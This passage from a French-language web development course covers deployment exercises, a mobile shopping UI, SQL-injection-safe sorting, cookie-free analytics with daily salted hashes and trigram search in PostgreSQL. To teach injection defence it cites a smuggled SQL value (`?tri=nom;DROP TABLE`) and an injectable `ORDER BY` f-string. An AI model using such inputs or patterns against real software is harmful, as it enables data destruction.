| `"/app/public": not found` | `frontend/public` est vide sur mon disque, et **Git ne garde pas les dossiers vides** | `RUN mkdir -p public` dans le Dockerfile |

Les deux ont été reproduites sur un **clone neuf** du dépôt avant d'être corrigées. Sans la CI, la première aurait cassé le premier déploiement sur le vrai serveur.

## Exercices

1. Dans `docker-compose.prod.yml`, ajoute temporairement `ports: ["8000:8000"]` au service `backend`. Quelle protection de D-027 vient de tomber ? Qu'est-ce que `ufw` aurait fait (indice : DEPLOIEMENT.md §4.2) ? Retire la ligne.
2. Pourquoi la sauvegarde s'exécute-t-elle avec la clé **publique**, alors que le test de restauration demande la clé **privée** ? Que se passerait-il si on mettait les deux dans `.env` ?
3. Écris la commande `find` qui liste les archives quotidiennes de plus de 14 jours **sans les supprimer**. Pourquoi vaut-il mieux la lancer avant d'ajouter `-delete` ?
4. Le manifeste compte les lignes de chaque table **après** `pg_dump`. Dans quel cas rare le test de restauration pourrait-il signaler une différence alors que la sauvegarde est bonne ?
5. Lance `docker compose -f docker-compose.prod.yml config` **sans** fichier `.env`. Lis le message. Pourquoi est-ce mieux qu'une valeur par défaut comme en développement ?

<details><summary>Correction de l'exercice 1</summary>

L'API devient joignable directement depuis Internet, sans passer par Caddy : sans HTTPS, sans en-têtes de sécurité, avec `/docs` (la carte complète de l'API) visible de tous. `ufw` ne l'aurait **pas** empêché : Docker écrit ses propres règles de pare-feu pour les ports publiés, avant celles d'`ufw`. C'est pourquoi la règle est « aucun `ports:` sauf sur Caddy », et pas « le pare-feu nous protège ».
</details>

<details><summary>Correction de l'exercice 2</summary>

Chiffrer ne demande que la clé publique ; seul le déchiffrement demande la clé privée. Le serveur fait la sauvegarde toutes les nuits, sans personne : il n'a besoin que de la publique. Le test et la restauration sont faits par une personne, qui apporte la clé privée le temps de l'opération puis l'efface (`shred -u`). Avec les deux clés dans `.env`, un pirate du serveur pourrait relire toutes les archives, y compris les copies distantes : le chiffrement ne protégerait plus de rien.
</details>

<details><summary>Correction de l'exercice 3</summary>

```sh
find sauvegardes/quotidien -name 'em2d-*.tar.age' -mtime +14 -print
```

`-print` montre ce qui **serait** supprimé. Une faute dans le motif ou dans le dossier (`sauvegardes/` au lieu de `sauvegardes/quotidien`, `-mtime -14` au lieu de `+14`) supprimerait les mauvais fichiers, et une sauvegarde supprimée ne se récupère pas. On vérifie la liste d'abord, puis on ajoute `-delete`.
</details>

<details><summary>Correction de l'exercice 4</summary>

Si une commande, un paiement ou une connexion (journal d'audit) arrive **entre** la fin de `pg_dump` et le comptage : la base comptée a une ligne de plus que la base sauvegardée. Le test signale alors une différence d'une ligne sur une table qui bouge. C'est pour cela que la sauvegarde tourne à 02:30, quand la boutique dort. Une sauvegarde parfaitement cohérente demanderait de compter dans la **même transaction** que `pg_dump` (instantané exporté) : une amélioration possible si l'activité de nuit augmente.
</details>

<details><summary>Correction de l'exercice 5</summary>

`docker compose` refuse et nomme la variable : « required variable POSTGRES_PASSWORD is missing a value: Définir POSTGRES_PASSWORD dans .env ». En développement, une valeur par défaut (`em2d_dev`) fait gagner du temps et ne risque rien. En production, une valeur par défaut serait un mot de passe **connu de quiconque lit le code** (il est écrit dans le dépôt). Mieux vaut un démarrage refusé qu'un site en ligne avec un mot de passe public.
</details>

---

# Intermède 4 — Un parcours d'achat pensé pour le téléphone (D-028)

« Plus professionnel et plus facile à utiliser » ne se décrète pas : on **mesure** d'abord. Un script Playwright a photographié les 15 pages du site à 390 px, à 360 px et à 1280 px (`docs/assets/parcours-achat/`, colonne « Avant »). Six freins sont apparus, classés par coût pour le client : en-tête de trois lignes, un seul produit par ligne (17 000 px à faire défiler pour 11 produits), pas de tri, prix hors de l'écran sur la fiche, panier en deux gestes, commande sans repère. On les traite dans cet ordre.

## 1. Deux colonnes : la grille, puis le contenu

Passer de `sm:grid-cols-2` à `grid-cols-2` ne prend qu'une seconde ; le vrai travail, c'est que la carte **tienne** dans 164 px de large. Pour cela :
- visuel en 4:3 ;
- nom en 14 px sur deux lignes (`line-clamp-2` et une hauteur minimale, pour que les prix restent alignés) ;
- prix scindé en deux : montant en gras, « FCFA » en petit.

```tsx
<p className="leading-tight font-bold tabular-nums">
  <span className="text-base sm:text-xl">{formatMontant(produit.prix_ttc)}</span>
  <span className="ml-1 text-xs font-semibold text-ink-muted">FCFA</span>
</p>
```

`tabular-nums` donne à tous les chiffres la même largeur : les prix de deux cartes voisines s'alignent. La vérification n'est pas visuelle seulement : le script compare `document.documentElement.scrollWidth` à la largeur de l'écran. S'ils diffèrent, quelque chose déborde (intermède 1).

## 2. Trier côté serveur, sans ouvrir la porte au SQL

Trier dans le navigateur ne trierait que la page affichée (12 produits sur 200). C'est donc l'API qui trie. Le danger : un paramètre d'URL qui finit dans un `ORDER BY`. La règle est de **ne jamais mettre le texte reçu dans la requête**, mais de s'en servir comme **clé** pour choisir parmi des clauses écrites d'avance :

```python
# catalogue/service.py
Tri = Literal["recents", "prix_asc", "prix_desc", "nom"]

_PRIX_TTC = Produit.prix_vente_ht * (1 + Produit.taux_tva / 100)

ORDRES: dict[Tri, Sequence] = {
    "recents": (Produit.cree_le.desc(), Produit.id.desc()),
    "prix_asc": (_PRIX_TTC.asc(), Produit.id),
    "prix_desc": (_PRIX_TTC.desc(), Produit.id),
    "nom": (Produit.nom, Produit.id),
}
...
requete.order_by(*ORDRES[tri])   # * déballe le tuple : order_by(a, b)
```

Trois idées à retenir :
- **`Literal` dans la signature de la route** (`tri: Annotated[service.Tri, Query()]`) : FastAPI refuse lui-même toute autre valeur, avec une erreur 422 et un message clair. Le service ne voit jamais `?tri=nom;DROP TABLE`.
- **Trier sur ce que voit le client** : le TTC, pas le HT. Avec un kit agricole à 0 % de TVA et un routeur à 18 %, l'ordre HT et l'ordre TTC diffèrent (c'est exactement le test `test_tri_par_prix_ttc_et_par_nom`).
- **Toujours un départage** (`Produit.id`). PostgreSQL ne promet aucun ordre entre deux lignes égales : sans lui, un produit à 45 000 FCFA pourrait apparaître en page 1 puis en page 2.

## 3. Un formulaire GET plutôt que du JavaScript

Le tri et le filtre sont un **vrai formulaire** dont la méthode est GET. Envoyé, il écrit ses champs dans l'URL : `/boutique?disponible=true&tri=prix_asc`. On y gagne une adresse partageable, un bouton Retour qui marche, et une page rendue par le serveur avec le bon tri. `next/form` évite le rechargement complet, et une ligne de JavaScript envoie le formulaire dès qu'une valeur change :

```tsx
<Form action="/boutique" onChange={(e) => e.currentTarget.requestSubmit()}>
  {q && <input type="hidden" name="q" value={q} />}  {/* garder la recherche en cours */}
  <input type="checkbox" name="disponible" value="true" defaultChecked={disponible} />
  <select name="tri" defaultValue={tri}>…</select>
  <noscript><button type="submit">Appliquer</button></noscript>
</Form>
```

Côté page, on **ne fait pas confiance à l'URL** : une valeur de tri inconnue (vieux lien, faute de frappe) retombe sur `"recents"` au lieu de déclencher une erreur 422.

**Piège rencontré** : `barre-tri.tsx` est un composant client (`"use client"`). En important `TRIS` depuis `api.ts`, il entraînait aussi les fonctions `"use cache"` de ce fichier, qui ne peuvent tourner que sur le serveur, et Next.js refusait de compiler. La solution : un petit fichier neutre, `lib/tris.ts`, sans aucune dépendance, que le serveur et le client importent tous les deux. Règle générale : **ce qu'un composant client importe part dans le navigateur, avec tout ce que ce fichier importe à son tour.**

## 4. Deux boutons, deux valeurs : le « − n + » sans JavaScript

Dans un formulaire, un bouton `submit` peut porter un `name` et une `value`. Le navigateur n'envoie que **le bouton cliqué** :

```tsx
<form action={modifierQuantite}>
  <input type="hidden" name="produit_id" value={produitId} />
  <button type="submit" name="quantite" value={quantite - 1}>−</button>
  <output>{quantite}</output>
  <button type="submit" name="quantite" value={quantite + 1}>+</button>
</form>
```

Un clic sur « + » envoie `quantite=3` : le bouton « Mettre à jour » n'a plus de raison d'exister. `useFormStatus` (appelé **dans** le formulaire, d'où un sous-composant) grise les boutons pendant l'envoi, pour éviter les doubles clics.

## 5. Observer au lieu d'écouter le défilement

La barre d'achat mobile doit apparaître quand l'encadré d'achat n'est pas visible. La mauvaise idée serait d'écouter `scroll`, qui se déclenche des dizaines de fois par seconde, et de recalculer les positions à chaque fois. La bonne idée : **`IntersectionObserver`**, le navigateur prévient seulement quand la visibilité change.

```tsx
useEffect(() => {
  const element = document.getElementById(cible);
  if (!element) return;
  const observateur = new IntersectionObserver(
    ([entree]) => setVisible(entree.intersectionRatio < 0.5),
    { threshold: [0, 0.5, 1] },   // prévenir à 0 %, 50 % et 100 % de visibilité
  );
  observateur.observe(element);
  return () => observateur.disconnect();   // nettoyage en quittant la page
}, [cible]);
```

Le seuil de 50 % a été trouvé **en regardant la capture** : avec `isIntersecting`, il suffisait que la bordure de l'encadré dépasse en bas de l'écran pour cacher la barre, alors que le prix restait invisible. Quand elle est cachée, la barre reçoit l'attribut `inert` : ni focus clavier ni clic sur un bouton hors de l'écran. Enfin, `body:has([data-barre-achat])` ajoute une marge basse, pour que la barre ne recouvre pas la fin du pied de page.

## Exercices

1. Ajoutez un tri « `stock` » (les produits les plus disponibles d'abord) : que faut-il modifier côté API, côté `tris.ts`, et dans les tests ?
2. Pourquoi `test_tri_par_prix_ttc_et_par_nom` crée-t-il un produit à 0 % de TVA ? Que deviendrait le test si tous les produits avaient le même taux ?
3. On remplace `ORDRES[tri]` par `text(f"ORDER BY {tri}")`. Avec `Literal` dans la route, est-ce encore dangereux ? Pourquoi le garde-t-on interdit quand même ?
4. Dans `QuantitePanier`, que se passe-t-il si on clique trois fois très vite sur « + » sans `useFormStatus` ?
5. La barre d'achat est cachée sur ordinateur (`lg:hidden`). Pourquoi n'est-elle pas utile là-bas ?

<details><summary>Correction de l'exercice 1</summary>

Côté API : ajouter `"stock"` au `Literal` `Tri` et une entrée `"stock": (Produit.stock_actuel.desc(), Produit.id)` dans `ORDRES`. Côté frontend : ajouter `stock: "Disponibilité"` dans `TRIS` : la liste déroulante et la validation de l'URL suivent toutes seules. Tests : un cas qui vérifie l'ordre. Attention cependant à D-022 : la boutique ne doit pas révéler le stock exact. Un tri par stock laisse deviner l'ordre des quantités, ce qui est une petite fuite. C'est une raison valable de **ne pas** l'ajouter.
</details>

<details><summary>Correction de l'exercice 2</summary>

Pour prouver que le tri se fait sur le **TTC**. Le kit coûte 50 000 HT = 50 000 TTC ; le routeur coûte 45 000 HT = 53 100 TTC. Trié sur le HT, le routeur passerait avant le kit ; trié sur le TTC, il passe après. Si tous les produits avaient le même taux, les deux ordres seraient identiques et le test passerait même avec un tri HT faux : il ne prouverait rien.
</details>

<details><summary>Correction de l'exercice 3</summary>

Avec `Literal`, `tri` ne peut valoir que quatre mots connus : pas d'injection possible **aujourd'hui**. Mais `prix_asc` n'est pas une colonne, donc la requête casserait. Surtout, la sécurité dépendrait d'une ligne écrite dans un **autre** fichier : le jour où quelqu'un élargit le type en `str` « pour essayer », l'injection est ouverte. Avec le dictionnaire, le texte reçu ne touche jamais le SQL, quelle que soit la validation en amont : deux protections valent mieux qu'une.
</details>

<details><summary>Correction de l'exercice 4</summary>

Les trois clics partent avec la **même** valeur (`quantite + 1` calculée sur l'affichage de départ, par exemple 3), puisque la page n'a pas encore été rafraîchie. Résultat : 3 au lieu de 5, et le client ne comprend pas. Avec `useFormStatus`, les boutons sont désactivés pendant l'envoi : le deuxième clic attend la nouvelle valeur.
</details>

<details><summary>Correction de l'exercice 5</summary>

Sur ordinateur, la fiche est en deux colonnes : l'encadré d'achat est à droite, en haut, visible dès l'arrivée, et la description est assez courte pour qu'il reste à l'écran. La barre ferait doublon. Sur téléphone, tout est empilé en une colonne : l'encadré passe sous la photo, puis disparaît quand on lit la suite. C'est là que la barre sert.
</details>


---

# Intermède 5 — Mesurer l'audience sans espionner (D-029)

Le fondateur demande « plus d'analyse du trafic ». Le réflexe du métier serait de coller le script de Google Analytics dans le `<head>` et de passer à autre chose. On ne le fait pas, pour trois raisons : ce script dépose des cookies, il envoie le parcours de chaque client à un tiers, et la loi (au Sénégal comme en Europe) impose alors un bandeau de consentement. On construit donc une mesure **maison**, qui répond aux questions de la boutique sans rien savoir de personne. C'est aussi un excellent exercice d'analyse de données de bout en bout : collecte, nettoyage, stockage, agrégation, visualisation.

## 1. Les questions d'abord, les données ensuite

En analyse de données, on part toujours des **questions**, puis on stocke le strict nécessaire pour y répondre :

| Question du fondateur | Donnée nécessaire |
|---|---|
| Combien de gens viennent ? | Distinguer deux visiteurs **le même jour** |
| D'où viennent-ils ? | Le domaine du site d'origine, la campagne |
| Qu'est-ce qu'ils regardent ? | Le chemin, le produit, la recherche |
| Où s'arrêtent-ils avant d'acheter ? | Le type de page et les événements panier / commande |
| Téléphone ou ordinateur ? | La largeur de l'écran |

Aucune de ces questions ne demande de savoir **qui** est le visiteur, ni de le reconnaître la semaine suivante. Ce constat guide tout le reste : c'est le principe de **minimisation des données**.

## 2. Compter des visiteurs sans les connaître : l'empreinte salée du jour

Pour compter les visiteurs, il faut reconnaître une même personne d'une page à l'autre. Sans cookie, il reste l'adresse IP et le navigateur (User-Agent). Mais stocker l'IP, c'est stocker une donnée personnelle. Le hachage seul ne suffit pas : il n'existe que 4 milliards d'adresses IPv4, et un ordinateur les hache toutes en quelques minutes pour retrouver celle qui donne un hachage connu.

La solution consiste à ajouter un **sel** : un secret aléatoire mélangé au texte avant le hachage, qui change chaque jour et qu'on oublie ensuite.

```python
# audience/collecte.py (simplifié : le vrai code prévoit aussi Redis en panne)
def sel_du_jour(jour: str) -> str:
    cle = f"audience:sel:{jour}"
    # SET ... NX : seul le premier processus du jour crée le sel, les autres le lisent
    client_redis.set(cle, secrets.token_hex(16), nx=True, ex=DUREE_SEL)  # 48 h
    return str(client_redis.get(cle))

def empreinte(adresse_ip: str, agent: str, maintenant: datetime | None = None) -> str:
    jour = (maintenant or datetime.now(DAKAR)).astimezone(DAKAR).date().isoformat()
    brut = f"{sel_du_jour(jour)}|{adresse_ip}|{agent}"
    return hashlib.sha256(brut.encode()).hexdigest()[:16]
```

À retenir :
- **`secrets.token_hex(16)`** et non `random` : `secrets` est fait pour les valeurs qu'un attaquant ne doit pas deviner.
- **`SET cle valeur NX EX 172800`** : `NX` veut dire « seulement si la clé n'existe pas ». Les quatre processus de l'API qui démarrent en même temps finissent avec **le même** sel, et `EX` le fait disparaître tout seul après 48 heures.
- **Le sel n'est jamais écrit dans PostgreSQL.** Une fois effacé de Redis, personne ne peut recalculer les empreintes de ce jour-là. Elles deviennent de simples étiquettes sans lien avec une IP.
- **Conséquence voulue** : le lendemain, la même personne a une autre empreinte. On sait compter les visites d'un jour, jamais suivre quelqu'un sur la semaine.

Une **visite**, c'est donc un couple (jour, empreinte). Tout le tableau de bord repose sur cette définition. Il faut l'écrire noir sur blanc (le chiffre de tête le rappelle : « Une visite = un visiteur un jour donné »), sinon chacun interprète le chiffre à sa façon.

## 3. Nettoyer à l'entrée, pas à la sortie

Une donnée sale stockée reste sale pour toujours. `enregistrer()` nettoie donc **avant** d'écrire :

| Entrée brute | Ce qu'on garde | Pourquoi |
|---|---|---|
| `https://www.google.com/search?q=routeur` | `google.com` | Le domaine suffit ; l'adresse complète peut contenir des données personnelles |
| `/suivi/9f1c…e2?nouvelle=1` | `/suivi` | Le jeton donne accès à une commande : c'est un secret |
| `?q=  Routeur   WIFI ` | `routeur wifi` | Minuscules et espaces réduits, pour regrouper les recherches identiques |
| User-Agent `Googlebot/2.1` | rien | Un robot n'est pas un client |
| Un membre de l'équipe connecté | rien | Il fausserait les chiffres |

`urllib.parse.urlsplit` découpe une adresse (`.hostname`, `.path`, `.query`), `parse_qs` lit les paramètres et `str.removeprefix("www.")` normalise le domaine. On ne fait jamais ce découpage avec des `split("/")` faits main : une adresse a trop de cas particuliers (port, identifiants, IPv6).

## 4. Envoyer sans gêner : `sendBeacon` et `after()`

Une mesure ne doit **jamais** ralentir un achat. Deux outils y répondent :

- **Dans le navigateur**, `navigator.sendBeacon("/mesure", blob)` confie l'envoi au navigateur, qui le fait en arrière-plan, même si l'onglet se ferme. Pas de `await`, pas de réponse à attendre. Comme Next.js change de page sans recharger, le composant `MesureAudience` écoute `usePathname()` et `useSearchParams()` et envoie une mesure à chaque changement.
- **Côté serveur**, dans la server action d'ajout au panier :

```ts
const [contexte, page] = await Promise.all([contexteVisiteur(), cheminDeLaPage()]);
after(() => envoyerMesure(contexte, { evenement: "ajout_panier", chemin: page, produit_id }));
```

`after()` (de `next/server`) exécute la fonction **après** l'envoi de la réponse : le client voit son panier mis à jour, puis la mesure part. Les en-têtes (`cookies()`, `headers()`) sont lus **avant**, parce qu'ils ne sont plus disponibles une fois la réponse partie.

Côté API, `POST /api/mesure` répond **toujours 204**, même si la mesure est refusée (robot, chemin invalide). Un attaquant n'apprend rien, et la page ne voit jamais d'erreur.

## 5. L'entonnoir en une requête SQL

L'entonnoir répond à la question « sur 100 visites, combien voient un produit, ajoutent au panier, commandent ? ». La difficulté : les événements sont des **lignes**, et il faut des **visites**. On regroupe par (jour, visiteur) et on résume chaque groupe par des booléens :

```sql
WITH ev AS (
    SELECT *, (cree_le AT TIME ZONE 'Africa/Dakar')::date AS jour
    FROM visites WHERE cree_le >= :debut AND cree_le < :fin
),
visites_jour AS (
    SELECT jour, visiteur,
           count(*) FILTER (WHERE evenement = 'vue')             AS pages,
           bool_or(evenement = 'vue' AND type_page = 'produit')  AS a_vu_produit,
           bool_or(evenement = 'ajout_panier')                   AS a_ajoute,
           bool_or(evenement = 'commande')                       AS a_commande,
           coalesce((array_agg(source ORDER BY cree_le)
                     FILTER (WHERE source <> 'interne'))[1], 'direct') AS source
    FROM ev GROUP BY jour, visiteur
)
SELECT count(*)                                AS visites,
       count(*) FILTER (WHERE a_vu_produit)    AS produit,
       count(*) FILTER (WHERE a_ajoute)        AS panier,
       count(*) FILTER (WHERE a_commande)      AS commande,
       count(*) FILTER (WHERE pages = 1)       AS rebonds
FROM visites_jour;
```

Trois outils à connaître :
- **`bool_or(condition)`** vaut vrai si **au moins une** ligne du groupe vérifie la condition. C'est le « est-ce que cette visite a… ? ».
- **`count(*) FILTER (WHERE …)`** compte seulement certaines lignes. Plusieurs compteurs tiennent dans un seul passage sur la table, là où il faudrait sinon une sous-requête par compteur.
- **`(array_agg(x ORDER BY t))[1]`** donne la première valeur du groupe dans l'ordre du temps (les tableaux SQL commencent à 1). On s'en sert pour la source de la visite : celle de la **première** page qui n'est pas interne.

Le **taux de conversion** est commandes ÷ visites. Le **rebond** est la part des visites d'une seule page. L'étape qui perd le plus de monde est calculée côté page et écrite en rouge : c'est là qu'il faut agir.

## 6. Un index qui pèse quelques kilo-octets : BRIN

Toutes les requêtes commencent par « sur cette période ». Un index B-tree sur `cree_le` marcherait, mais il grossit avec la table, ligne par ligne. Or la table `visites` a une propriété précieuse : on n'y ajoute qu'**à la fin**, dans l'ordre du temps. Les lignes du 3 décembre sont physiquement voisines.

Un index **BRIN** (*Block Range INdex*) exploite cela : pour chaque groupe de 128 pages du disque, il retient seulement la date minimale et maximale. Pour « novembre », PostgreSQL saute les groupes dont l'intervalle ne touche pas novembre.

```sql
CREATE INDEX visites_cree_le_brin ON visites USING brin (cree_le);
```

Piège : l'index ne sert que si l'on filtre **la colonne elle-même**. `WHERE cree_le >= '2026-11-01 00:00+00'` l'utilise. `WHERE (cree_le AT TIME ZONE 'Africa/Dakar')::date >= '2026-11-01'` l'ignore, parce que PostgreSQL devrait calculer l'expression sur chaque ligne. On convertit donc les bornes (minuit à Dakar) en horodatages **avant** la requête.

## 7. Des données de démonstration reproductibles

Un tableau de bord vide ne se teste pas, et on ne peut pas attendre deux mois de vrais visiteurs. `donnees_demo.py` simule 60 jours de trafic :

```python
# simplifié : le vrai code tire source, appareil et heure avec la même méthode
alea = random.Random(2026)          # une graine fixe : le même « hasard » à chaque lancement
source = alea.choices(SOURCES, weights=[35, 30, 20, 8, 7])[0]
```

- **`random.Random(graine)`** crée un générateur indépendant et reproductible : deux lancements donnent exactement les mêmes données, donc des captures et des bogues reproductibles.
- **`choices(..., weights=...)`** tire au sort avec des probabilités inégales (plus de mobiles que d'ordinateurs, plus de visites le soir).
- Le script **refuse de tourner en production**, et chaque capture porte la mention « données simulées ». Des chiffres inventés ne doivent jamais passer pour du vrai trafic.

Au passage, ruff a signalé l'erreur **B023**, une fermeture (*closure*) définie dans une boucle :

```python
# schéma du problème, pas le code exact
for jour in jours:
    instants = sorted(..., key=lambda t: abs(t - jour))   # B023 : « jour » est lu plus tard
```

Une fonction définie dans une boucle ne capture pas la **valeur** de `jour`, elle capture la **variable**. Si la fonction est appelée après la boucle, toutes voient la dernière valeur. Ici l'appel est immédiat, donc pas de bogue réel, mais le code est fragile. Le remède : sortir le corps de la boucle dans une fonction (`simuler_visite(jour, …)`) qui reçoit `jour` en paramètre.

## 8. Ce que les données ont déjà appris

Premier test réel : une recherche « wifi » ne renvoie **aucun** produit, alors que « Routeur Wi-Fi 6 » est au catalogue. La raison se voit dans PostgreSQL :

```sql
SELECT to_tsvector('french', 'Routeur Wi-Fi 6');
-- 'wi-f':2 'wi':3 'fi':4 'routeur':1 '6':5
```

L'analyseur coupe « Wi-Fi » en `wi-f`, `wi` et `fi` : « wifi » ne correspond à aucun de ces mots. Sans le tableau « Recherches sans résultat », personne ne l'aurait remarqué, et les clients qui tapent « wifi » seraient partis. C'est exactement à cela que sert l'analyse du trafic : **transformer un comportement invisible en tâche concrète**. Ici, ajouter des synonymes, ou une recherche par trigrammes (`pg_trgm`) qui tolère les variantes : c'est ce que fait l'intermède 6.

## Exercices de l'intermède 5

1. Pourquoi le sel est-il gardé 48 heures et pas 24 ?
2. Écrivez la requête qui donne, pour la période, le nombre de visites venues d'un **moteur de recherche** qui ont **ajouté au panier sans commander**.
3. Un collègue propose de stocker l'empreinte **sans sel**, « puisqu'elle est hachée ». Expliquez en deux phrases pourquoi c'est une mauvaise idée.
4. Le fondateur publie un lien sur WhatsApp. Écrivez l'adresse à partager pour que ces visites apparaissent comme une campagne « noel » dans le tableau des sources.
5. Pourquoi l'ajout au panier est-il mesuré côté **serveur** (server action) plutôt que par la balise du navigateur ?

<details><summary>Correction de l'exercice 1</summary>

La clé du jour est créée au premier passage de la journée. Avec 24 h, elle couvrirait donc déjà le reste de ce jour : 24 h suffiraient presque toujours. Les 48 h ajoutent une **marge**, par exemple si l'horloge de l'API et celle de Redis sont légèrement décalées, ou si une mesure de 23 h 59 est traitée à 0 h 01 et demande encore le sel de la veille. Au-delà de deux jours, le sel ne sert plus à rien : on l'oublie. Cette marge ne coûte rien à la vie privée, car le sel ne quitte jamais Redis.
</details>

<details><summary>Correction de l'exercice 2</summary>

```sql
WITH ev AS (
    SELECT *, (cree_le AT TIME ZONE 'Africa/Dakar')::date AS jour
    FROM visites WHERE cree_le >= :debut AND cree_le < :fin
),
visites_jour AS (
    SELECT jour, visiteur,
           bool_or(evenement = 'ajout_panier') AS a_ajoute,
           bool_or(evenement = 'commande')     AS a_commande,
           coalesce((array_agg(source ORDER BY cree_le)
                     FILTER (WHERE source <> 'interne'))[1], 'direct') AS source
    FROM ev GROUP BY jour, visiteur
)
SELECT count(*) FROM visites_jour
WHERE source = 'moteur' AND a_ajoute AND NOT a_commande;
```

C'est le nombre de « paniers abandonnés » venus de Google : un bon indicateur pour savoir si le prix affiché dans les résultats de recherche correspond à celui de la boutique.
</details>

<details><summary>Correction de l'exercice 3</summary>

Sans sel, l'empreinte d'une IP est toujours la même : on peut suivre une personne sur des mois, ce qui fait de l'empreinte une donnée personnelle. Et comme il n'y a que 4 milliards d'adresses IPv4, il suffit de toutes les hacher (quelques minutes) pour retrouver l'IP derrière chaque empreinte.
</details>

<details><summary>Correction de l'exercice 4</summary>

`https://em2d.sn/boutique?utm_source=whatsapp&utm_campaign=noel`

`utm_source` fait classer la visite en source `campagne` (il l'emporte sur le site d'origine, souvent absent avec WhatsApp), et `utm_campaign` est enregistré dans la colonne `campagne`.
</details>

<details><summary>Correction de l'exercice 5</summary>

Trois raisons. La server action s'exécute même sans JavaScript (le formulaire HTML fonctionne seul). Un bloqueur de publicité peut couper la balise, mais pas le serveur. Enfin, on ne mesure que les ajouts **réussis** : l'action sait si l'ajout a vraiment eu lieu, alors que le navigateur ne connaît que le clic.
</details>

---

# Intermède 6 — Une recherche qui pardonne (D-030)

L'intermède 5 s'est conclu sur une découverte : « wifi » ne trouvait pas le « Routeur Wi-Fi 6 ». C'est le cycle complet de l'analyse de données : **mesurer** (le tableau des recherches sans résultat), **comprendre** (`to_tsvector` découpe « Wi-Fi »), **corriger**, puis **vérifier** que la correction ne casse rien d'autre. Cet intermède est la troisième étape, et surtout la quatrième.

## 1. Les trigrammes en une minute

L'extension **pg_trgm** compare des textes caractère par caractère, sans rien comprendre à la langue. Elle découpe chaque mot, entouré de deux espaces devant et un derrière, en suites de 3 caractères :

```sql
SELECT show_trgm('sol');      -- {"  s"," so","ol ","sol"}
SELECT word_similarity('imprimente', 'imprimante laser');   -- 0.57
```

`word_similarity(a, b)` mesure à quel point `a` ressemble au **mot de `b` qui lui ressemble le plus**, de 0 à 1. Une faute de frappe change 2 ou 3 trigrammes sur une dizaine : la ressemblance reste élevée. Un tout autre mot n'en partage presque aucun.

C'est complémentaire du plein texte (D-017), qui comprend le français (« routeurs » → `routeur`) mais exige des mots exacts.

## 2. Pourquoi la similarité seule ne suffit pas

Premier réflexe : « cherchons tout ce qui ressemble à plus de 0,5 ». L'expérience sur le vrai catalogue l'a démenti :

| Recherche | Résultat à 0,5 | Problème |
|---|---|---|
| `wifi` | rien | `word_similarity('wifi', 'wi fi')` = 0,4 : pour les trigrammes, « wi » et « fi » sont deux petits mots |
| `cable` | câble **et** ordinateur portable (0,50) | faux positif |
| `sol` | capteur **et** souris (0,50) | faux positif |
| `INF-0004` (n'existe pas) | INF-0001, 0002, 0003 | une référence doit être exacte |

D'où deux idées, qui font tout le design :

- **Compacter** pour régler l'écriture : sans tirets ni espaces, « Wi-Fi », « wi fi » et « wifi » deviennent tous `wifi`, et une simple recherche de sous-chaîne suffit. C'est exact, pas approché.
- **N'approcher qu'en dernier recours** : si le client a écrit juste, la tolérance n'apporte que du bruit (« cable » ressemble à « capable » à 0,83). On ne la sort que quand rien d'exact n'a été trouvé.

## 3. Des fonctions qu'on peut indexer : `IMMUTABLE`

On veut un index sur `compacter(nom || ' ' || marque || ' ' || reference)`. PostgreSQL n'accepte d'indexer une expression que si elle est **`IMMUTABLE`** : même entrée, même sortie, pour toujours. Sinon l'index pourrait mentir.

```sql
CREATE FUNCTION normaliser(t text) RETURNS text
    LANGUAGE sql IMMUTABLE PARALLEL SAFE STRICT
    RETURN replace(lower(public.unaccent('public.unaccent'::regdictionary, t)), '-', '');

CREATE FUNCTION compacter(t text) RETURNS text
    LANGUAGE sql IMMUTABLE PARALLEL SAFE STRICT
    RETURN regexp_replace(normaliser(t), '[^a-z0-9]+', '', 'g');
```

- `unaccent(t)` seule n'est que `STABLE` : elle lit un dictionnaire qu'on pourrait modifier. En nommant le dictionnaire et le schéma, et en déclarant notre fonction `IMMUTABLE`, **on prend l'engagement** à la place de PostgreSQL. Si on changeait le dictionnaire, il faudrait `REINDEX`.
- `STRICT` : avec `NULL` en entrée, la fonction renvoie `NULL` sans s'exécuter.
- `RETURN expression` (PostgreSQL 14+) : le corps est analysé à la création, donc une faute de frappe dans le SQL est détectée tout de suite, pas au premier appel.
- **Le texte du client passe par les mêmes fonctions** (`func.compacter(mot)` côté SQLAlchemy). Si l'on avait réécrit la normalisation en Python, le moindre écart (le « œ », par exemple) ferait rater des correspondances.

Ensuite, des index GIN de trigrammes :

```sql
CREATE INDEX produits_compact_idx ON produits
    USING gin (compacter(nom || ' ' || coalesce(marque, '') || ' ' || reference) gin_trgm_ops);
```

`gin_trgm_ops` range chaque trigramme du texte. Il accélère `LIKE '%tplink%'` (impossible avec un index B-tree, à cause du `%` du début), les expressions régulières, et l'opérateur de ressemblance `<%`.

## 4. Construire la condition morceau par morceau

En SQLAlchemy, une condition est un objet : on peut la fabriquer dans une boucle, puis tout combiner.

```python
def _mot_present(mot: str):
    compact = func.compacter(mot)
    entier = func.concat(literal_column(r"'\m'"), compact, literal_column(r"'\M'"))
    return and_(
        func.length(compact) > 0,                        # « - » seul deviendrait '' : écarté
        or_(TEXTE_COMPACT.contains(compact),             # LIKE '%tplink%' dans le nom
            TEXTE_MOTS.op("~")(entier)),                 # mot entier dans la description
    )

par_mot = and_(*[_mot_present(m) for m in _mots(texte)])  # TOUS les mots
condition = or_(plein_texte, par_mot, entiere)
```

- **`.op("~")`** et **`.op("<%")`** : pour un opérateur PostgreSQL que SQLAlchemy ne connaît pas, on le nomme. Le texte reste un paramètre.
- **`\m` et `\M`** sont les bornes de mot des expressions régulières PostgreSQL : `\mwifi\M` trouve « connexion wifi » mais pas « wifistar ». C'est sans danger parce que `compacter()` ne laisse passer que `a-z0-9` : aucun caractère spécial ne peut entrer dans le motif.
- **Le piège du `'%%'`** : un mot fait de ponctuation seule (`-`, `%`) se compacte en chaîne vide, et `LIKE '%' || '' || '%'` vaut `LIKE '%%'`, qui trouve **tout**. D'où `length(compact) > 0`, couvert par un test.

Le niveau 2 n'est essayé que si le niveau 1 compte zéro :

```python
total = compter(requete.where(exacte))
if total == 0:
    _fixer_seuil(db)    # SET LOCAL pg_trgm.word_similarity_threshold = 0.55
    total = compter(requete.where(condition_approchee(texte)))
```

`SET LOCAL` ne vaut que pour la transaction en cours : le réglage ne déborde pas sur les autres requêtes de la connexion, qui est réutilisée par d'autres visiteurs.

## 5. Choisir un seuil avec des données, pas au feeling

